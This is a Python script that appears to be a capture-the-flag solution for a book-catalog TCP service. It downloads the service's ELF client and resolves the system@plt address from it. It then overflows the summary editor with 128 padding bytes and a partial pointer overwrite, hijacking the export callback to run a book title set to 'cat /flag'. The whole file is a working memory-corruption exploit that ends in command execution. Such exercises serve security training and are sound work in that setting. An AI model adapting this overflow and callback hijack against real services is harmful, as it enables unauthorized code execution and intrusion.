#!/usr/bin/env python3

import json
import re
import socket
import sys
import tempfile
import urllib.parse
import urllib.request
from pathlib import Path

from elftools.elf.elffile import ELFFile


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")
DOWNLOAD_PATH_RE = re.compile(r'href=["\']([^"\']+)["\']', re.IGNORECASE)


def load_config() -> dict:
    path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    return json.loads(path.read_text(encoding="utf-8"))


def fetch_text(url: str) -> str:
    with urllib.request.urlopen(url, timeout=10) as response:
        return response.read().decode("utf-8", errors="ignore")


def discover_download_url(landing_url: str) -> str:
    print("[1/7] Opening the public landing page to discover the downloadable client.")
    html = fetch_text(landing_url)
    matches = DOWNLOAD_PATH_RE.findall(html)
    for path in matches:
        if "stack" in path.lower() or "client" in path.lower():
            url = urllib.parse.urljoin(landing_url, path)
            print(f"      Discovered client download URL: {url}")
            return url
    raise AssertionError("download link not found on landing page")


def fetch_binary(download_url: str) -> bytes:
    print("[2/7] Downloading the public client binary for offline inspection.")
    with urllib.request.urlopen(download_url, timeout=10) as response:
        return response.read()


def save_binary(blob: bytes) -> Path:
    handle = tempfile.NamedTemporaryFile(prefix="stackshelf-", delete=False)
    with handle:
        handle.write(blob)
    return Path(handle.name)


def resolve_plt_symbol(binary_path: Path, symbol_name: str) -> int:
    print(f"[3/7] Resolving the {symbol_name}@plt entry from the downloaded ELF.")
    with binary_path.open("rb") as handle:
        elf = ELFFile(handle)
        relocation_section = None
        for section_name in (".rela.plt", ".rela.plt.sec", ".rel.plt"):
            relocation_section = elf.get_section_by_name(section_name)
            if relocation_section is not None:
                break
        if relocation_section is None:
            raise AssertionError("plt relocation section not found")

        symbol_section = elf.get_section(relocation_section["sh_link"])
        secure_plt = elf.get_section_by_name(".plt.sec")
        legacy_plt = elf.get_section_by_name(".plt")
        if secure_plt is None and legacy_plt is None:
            raise AssertionError("plt section not found")

        for index, relocation in enumerate(relocation_section.iter_relocations()):
            symbol = symbol_section.get_symbol(relocation["r_info_sym"])
            if symbol.name != symbol_name:
                continue

            if secure_plt is not None:
                entry_size = int(secure_plt["sh_entsize"]) or 16
                address = int(secure_plt["sh_addr"]) + entry_size * index
            else:
                entry_size = int(legacy_plt["sh_entsize"]) or 16
                address = int(legacy_plt["sh_addr"]) + entry_size * (index + 1)
            print(f"      Resolved {symbol_name}@plt at 0x{address:x}")
            return address
    raise AssertionError(f"plt entry not found: {symbol_name}")


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    chunks = []
    while marker not in b"".join(chunks):
        chunk = sock.recv(4096)
        if not chunk:
            raise AssertionError("connection closed before expected prompt")
        chunks.append(chunk)
    return b"".join(chunks)


def send_line(sock: socket.socket, value: str) -> None:
    sock.sendall(value.encode("utf-8") + b"\n")


def send_bytes_line(sock: socket.socket, value: bytes) -> None:
    sock.sendall(value + b"\n")


def find_menu_choice(menu_text: str, label: str) -> int:
    target = label.casefold()
    for line in menu_text.splitlines():
        stripped = line.strip()
        if ")" not in stripped:
            continue
        number_text, _, description = stripped.partition(")")
        if description.strip().casefold() == target:
            return int(number_text)
    raise AssertionError(f"menu option not found: {label}")


def expect_choice_prompt(sock: socket.socket) -> str:
    return recv_until(sock, b"choice: ").decode("utf-8", errors="ignore")


def add_book(sock: socket.socket, menu: dict[str, int], title: bytes, author: str, summary: str) -> None:
    send_line(sock, str(menu["add book"]))
    recv_until(sock, b"slot (0-7):\n")
    send_line(sock, "0")
    recv_until(sock, b"title: ")
    send_bytes_line(sock, title)
    recv_until(sock, b"author: ")
    send_line(sock, author)
    recv_until(sock, b"summary: ")
    send_line(sock, summary)
    expect_choice_prompt(sock)


def overwrite_renderer(sock: socket.socket, menu: dict[str, int], target_address: int) -> None:
    send_line(sock, str(menu["edit summary"]))
    recv_until(sock, b"slot (0-7):\n")
    send_line(sock, "0")
    recv_until(sock, b"replacement length (1-256):\n")

    pointer_tail = target_address.to_bytes(8, "little")[:3]
    payload = b"A" * 128 + pointer_tail
    send_line(sock, str(len(payload)))
    recv_until(sock, b"replacement summary: ")
    send_bytes_line(sock, payload)
    expect_choice_prompt(sock)


def export_book(sock: socket.socket, menu: dict[str, int]) -> str:
    send_line(sock, str(menu["export book"]))
    recv_until(sock, b"slot (0-7):\n")
    send_line(sock, "0")
    chunks = []
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        chunks.append(chunk)
        text = b"".join(chunks).decode("utf-8", errors="ignore")
        if FLAG_RE.search(text):
            return text
        if "choice: " in text:
            return text
    return b"".join(chunks).decode("utf-8", errors="ignore")


def exploit_service(host: str, port: int, system_plt: int) -> str:
    print("[4/7] Connecting to the public TCP catalog service.")
    with socket.create_connection((host, int(port)), timeout=10) as sock:
        sock.settimeout(10)
        menu_text = expect_choice_prompt(sock)
        menu = {
            label: find_menu_choice(menu_text, label)
            for label in ("add book", "edit summary", "export book")
        }

        print("[5/7] Creating a normal catalog entry whose title will become the command string.")
        add_book(sock, menu, b"cat /flag", "Reference Desk", "branch circulation record")

        print("[6/7] Overflowing the summary editor to replace the export callback with system@plt.")
        overwrite_renderer(sock, menu, system_plt)
        text = export_book(sock, menu)

    match = FLAG_RE.search(text)
    if not match:
        raise AssertionError("flag not present after export")
    return match.group(0)


def main() -> int:
    config = load_config()

    try:
        download_url = discover_download_url(config["landing_url"])
        blob = fetch_binary(download_url)
        saved_path = save_binary(blob)
        print(f"      Saved a local copy for inspection at {saved_path}")
        system_plt = resolve_plt_symbol(saved_path, "system")
        flag = exploit_service(config["host"], int(config["port"]), system_plt)
    except (KeyError, OSError, ValueError, AssertionError, urllib.error.URLError) as exc:
        print(exc, file=sys.stderr)
        return 1

    print("[7/7] Recovered the flag from the command output returned by the service.")
    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
